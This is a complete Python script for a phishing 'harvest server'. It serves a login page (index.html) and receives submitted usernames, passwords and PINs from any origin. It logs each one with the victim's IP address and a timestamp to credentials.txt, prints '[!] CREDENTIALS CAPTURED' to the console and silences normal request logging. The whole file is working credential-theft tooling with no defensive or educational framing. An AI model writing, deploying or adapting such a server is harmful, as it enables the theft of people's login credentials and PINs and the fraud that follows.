import http.server
import urllib.parse
import json
import datetime

LOG_FILE = "credentials.txt"
CORS_ORIGIN = "*"

class Handler(http.server.BaseHTTPRequestHandler):
    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", CORS_ORIGIN)
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()

    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Access-Control-Allow-Origin", CORS_ORIGIN)
            self.end_headers()
            with open("index.html", "rb") as f:
                self.wfile.write(f.read())
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        length = int(self.headers["Content-Length"])
        body = self.rfile.read(length).decode()
        params = urllib.parse.parse_qs(body)

        username = params.get("username", [""])[0]
        password = params.get("password", [""])[0]
        pin = params.get("pin", [""])[0]

        entry = {
            "time": datetime.datetime.now().isoformat(),
            "ip": self.client_address[0],
            "username": username,
            "password": password,
            "pin": pin
        }

        with open(LOG_FILE, "a") as f:
            f.write(json.dumps(entry) + "\n")

        print(f"\n[!] CREDENTIALS CAPTURED:")
        print(f"    IP: {self.client_address[0]}")
        print(f"    User: {username}")
        print(f"    Pass: {password}")
        print(f"    PIN:  {pin}")
        print(f"    Time: {entry['time']}")

        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", CORS_ORIGIN)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.end_headers()
        self.wfile.write(json.dumps({"status": "ok"}).encode())

    def log_message(self, format, *args):
        pass

port = 8080
server = http.server.HTTPServer(("0.0.0.0", port), Handler)
print(f"[+] Harvest server running on port {port}")
print(f"[+] Credentials saved to {LOG_FILE}")
server.serve_forever()
